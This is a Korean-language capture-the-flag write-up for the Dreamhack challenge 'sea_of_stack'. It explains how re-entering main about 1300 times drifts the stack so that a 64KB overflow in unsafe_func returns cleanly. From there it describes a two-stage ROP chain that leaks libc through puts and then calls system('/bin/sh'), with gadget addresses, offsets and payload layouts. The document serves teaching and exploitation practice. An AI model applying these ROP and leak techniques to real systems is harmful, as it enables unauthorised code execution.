# Sea of Stack — Writeup

> dreamhack `sea_of_stack` / libc 2.35 (Ubuntu 22.04)
> 한 줄 요약: **거대한 스택 쓰기(unsafe_func)는 "함정"처럼 보이지만, `main`을 수천 번
> 재진입시켜 스택을 아래로 흘려(drift) 쓰기가 매핑 안에 들어오게 만들면 평범한 ROP가 된다.**

---

## 1. 보호기법 / 환경

```
Arch:   amd64-64-little
RELRO:  Full RELRO        # .got 쓰기 불가
Stack:  No canary
NX:     enabled           # 스택/데이터 실행 불가
PIE:    No PIE (0x400000) # 바이너리 주소 고정
SHSTK/IBT: ELF 노트엔 있으나 원격 런타임에서 비강제
libc:   2.35 (원격)
```

- No PIE → 바이너리 가젯/주소 전부 하드코딩 가능.
- Full RELRO → GOT overwrite 불가.
- NX → 셸코드 불가. libc leak 후 ret2libc 필요.

---

## 2. 바이너리 구조

### main 스택 프레임 (`sub rsp,0x30`)

| 오프셋 | 용도 |
|---|---|
| `rbp-0x30` | `B` (gift write 값, 6바이트 read) |
| `rbp-0x28` | `A` (gift write 대상 주소, 8바이트 read) |
| `rbp-0x20` | `name` (16바이트 read) |
| `rbp-0x4`  | `choice` |

### gift — 임의 8바이트 쓰기 (진짜 취약점 아님, "부트스트랩"용)

```c
read_input(name, 16);
if (strcmp(name,"Decision2Solve")==0 && gotPresent==0) {
    read_input(&A, 8);        // A = 쓸 주소
    read_input(&B, 6);        // B = 쓸 값(6바이트 + 상위 2바이트 leftover=0)
    *A = B;                   // ← 임의 주소에 1회 쓰기
    gotPresent = 1;           // 이후론 gift 스킵
}
print_menu();                // "... > "
choice = read_number();      // read(0, buf, 0xe) : 한 번에 최대 14바이트 greedy
if (choice==1) safe();       // call [0x404010]
else if (choice==2) unsafe();// call [0x404018]
```

- `safe`(`0x404010`) 초기값 = `safe_func`(`0x4013f0`)
- `unsafe`(`0x404018`) 초기값 = `unsafe_func`(`0x401426`)
- 두 포인터는 `.data`(쓰기 가능). gift 로 덮을 수 있다.
- `gotPresent` 는 gift 실행 끝에서 반드시 1이 되므로 gift 는 **딱 한 번**만 쓸 수 있다.

### read_input / read_number 동작 (중요)

- `read_input(buf, n)` : `read(0,&c,1)` 로 **정확히 n바이트**를 1바이트씩 저장.
  개행으로 멈추지 않음(마지막 바이트가 `\n`이면 `\0`으로 바꿀 뿐).
- `read_number()` : `read(0,buf,0xe)` **단일 read 로 최대 14바이트**(greedy) → `atoi`.

### unsafe_func — "Sea of Stack" 의 핵심

```c
void unsafe_func(){
    char buf[0x20];              // rbp-0x20
    read_input(buf, 0x10000);    // buf 에서 "위쪽"으로 정확히 64KB 기록
}
```

`buf + 0x28` 이 `unsafe_func` 의 return address. 평범하게 보면 **BOF ROP** 지점이다.

---

## 3. 왜 그냥 ROP 가 안 되는가 (함정)

`read_input(buf, 0x10000)` 은 `buf`(스택) 에서 **높은 주소 쪽으로** 정확히 64KB 를 쓴다.
평소 `buf` 는 스택 top 바로 아래(수 KB)라서, 64KB 를 위로 쓰면 **스택 매핑을 넘어
`read_input` 루프 안에서 즉시 SIGSEGV** 한다. return 을 못 하니 ROP 체인에 도달조차 못 한다.

```python
# 검증: 그냥 unsafe_func 에 payload 를 넣으면
p.poll() == -11   # SIGSEGV
```

→ 원래 `exploit.py` 가 이걸로 실패했다. "unsafe_func 는 함정" 이라는 결론은 **절반만 맞다.**

---

## 4. 핵심 트릭 — 스택을 "흘린다" (drift)

`read_input` 이 위로 64KB 를 쓰는 게 문제라면, **`buf` 자체를 스택 top 에서 충분히
아래로 내려두면** `buf+0x10000` 이 매핑 안에 들어와 정상적으로 return 한다.

어떻게 `buf`(=rsp) 를 내릴까? → **`main` 을 끝없이 재진입**시킨다.

1. gift 로 `*safe(0x404010) = main(0x401446)`.
2. 메뉴에서 `1` 선택 = `call [safe]` = **`call main`**.
   - `call` 이 복귀주소를 push 하고 `main` 이 **다시 return 하지 않으므로**
     재진입 1회마다 `rsp` 가 약 `0x40` 씩 **영구히** 내려간다(복귀 안 하는 중첩 호출).
3. 이를 **~1300회** 반복 → `rsp` 가 약 80KB(`1300 × 0x40 ≈ 0x14000`) 하강.
   - `0x14000 > 0x10000` 이므로 이제 `buf+0x10000` 이 top 을 안 넘는다!
4. 그 상태에서 `unsafe_func`(옵션 2) 호출 → `read_input(0x10000)` 정상 완료 → **return → ROP 실행.**

> `gotPresent` 는 이미 1 이라 재진입 때 gift 는 스킵된다(name 은 아무거나 OK).
> drift 는 많을수록 안전(buf 가 더 깊어짐). 하한은 스택 top 거리(~1024), 상한은 8MB 소진 전까지 넉넉.

---

## 5. 익스플로잇 단계

### 가젯 / 상수 (No PIE)

```
SAFE        = 0x404010        # safe 함수포인터(.data)
MAIN        = 0x401446
UNSAFE_FUNC = 0x401426        # read_input(buf,0x10000)
RET         = 0x40129e        # ret          (정렬)
POP_RDI     = 0x40129b        # pop rdi ; nop ; pop rbp ; ret
PUTS_PLT    = 0x4010c0
PUTS_GOT    = 0x403fa8
OFF         = 0x28            # buf(0x20) + saved rbp(8)
```

### Stage 0 — bootstrap

```
name = "Decision2Solve\0\0"   # gift 발동
A    = 0x404010 (safe)
B    = 0x401446 (main)        # sendline 끝 개행은 read_input 이 \0 처리 → 6번째=0
=> *safe = main
```

### Stage 1 — drift + leak

- 옵션 `1` 을 ~1300회 반복해 스택을 흘린다.
- 마지막에 옵션 `2` → `unsafe_func` → `read_input(0x10000)` 에 ROP:

```
[0x28 패딩]
ret                      # 16바이트 정렬
pop rdi ; (pop rbp) ; ret
  rdi = puts@got
  rbp = dummy
puts@plt                 # puts(puts@got) → libc leak
unsafe_func              # stage2 위해 다시 unsafe_func 호출(또 0x10000 읽음)
```

```python
libc_base = leak - libc.sym['puts']   # 페이지 정렬(...000)이면 성공
```

### Stage 2 — system("/bin/sh")

두 번째 `unsafe_func` read 에 ROP:

```
[0x28 패딩]
pop rdi ; (pop rbp) ; ret
  rdi = "/bin/sh"
  rbp = dummy
system
```

> **정렬 주의**: `system` 진입 시 `rsp` 가 16정렬이어야 `movaps` 가 안 터진다.
> 이 경로의 정렬은 "바이너리 + drift" 로 결정(libc 버전 무관)되며, stage2 는 **RET 패딩 없이(ALIGN=0)**
> 가 올바른 정렬이다. (참고 익스가 `system+0x1b` 를 쓴 건 그쪽 체인에 ret 가 하나 더 있어
> 어긋났기 때문. 즉 `ALIGN=0 + 평범한 system` 이 정석.)

---

## 6. 원격 최적화 — drift 를 "배치"로

재진입 1300회를 매번 prompt 동기(`sendlineafter`)로 하면 왕복 **2600회** → 원격에선
**수 분**이 걸리고 출력이 없어 멈춘 듯 보인다(→ Ctrl-C 오해). `recv` 블록은 크래시가 아니라 **느린 것**.

`read_number` 가 **한 번의 read 로 14바이트** 를 읽는 점을 이용:

- 한 사이클 = `[옵션 14바이트("1"+\0패딩)] + [name 16바이트]` = 30바이트
- `read_number` 가 14바이트를 통째로 소비(`atoi("1")=1`), `read_input(name)` 이 다음 16바이트 소비
  → **경계가 안 어긋난다.**
- 여러 사이클(예: 100개)을 한꺼번에 보내고 배너 출력만 비워주면 왕복이 **수십 회(~5초)** 로 급감.
- 배치 후 `recvrepeat` 로 출력 완전히 비우고 → `recvn(6)` 으로 leak 수신.

```
[*] drift 1300/1300
[+] puts  leak : 0x7f....5860
[+] libc base  : 0x7f....000
[+] shell!
$ id → uid=...   (elapsed ~5s)
```

---

## 7. 전체 익스 코드

`exploit_dev.py` 참조 (로컬: `python3 exploit_dev.py`, 원격: `python3 exploit_dev.py r`).
핵심 흐름:

```
gift(*safe=main)
 → [OPT1(14)+NAME(16)] × 1300 배치 전송(스택 흘리기)
 → OPT2 → unsafe_func
 → stage1 ROP: puts(puts@got) leak + unsafe_func 재호출
 → libc_base 계산
 → stage2 ROP: system("/bin/sh")
 → shell
```

libc 2.35 오프셋: `puts=0x80ed0`, `system=0x50d60`, `/bin/sh=0x1d8698`.

---

## 8. 교훈

1. **"거대한 스택 쓰기 = 함정" 으로 단정하지 말 것.** 재진입/재귀로 스택을 흘려(drift)
   쓰기 범위가 매핑 안에 들어오게 만들면 평범한 BOF/ROP 가 성립한다. ← "Sea of Stack"
2. 함수포인터(`safe`)를 `main` 으로 덮어 `call [ptr]=main` 으로 **깨끗한 재진입**을 만든다
   (복귀 안 하는 중첩 호출 → rsp 하강).
3. **로컬 OK 인데 원격 "멈춤"** 이면 크래시가 아니라 "왕복 과다로 느린 것" 일 수 있다.
   greedy read(`read(0,buf,0xe)`)를 이용한 입력 배치 + 진행 로그로 해결.
4. `system` `movaps` 정렬은 libc 가 아니라 바이너리+스택 상태로 결정 → `ret` 패딩 개수로 맞춘다.
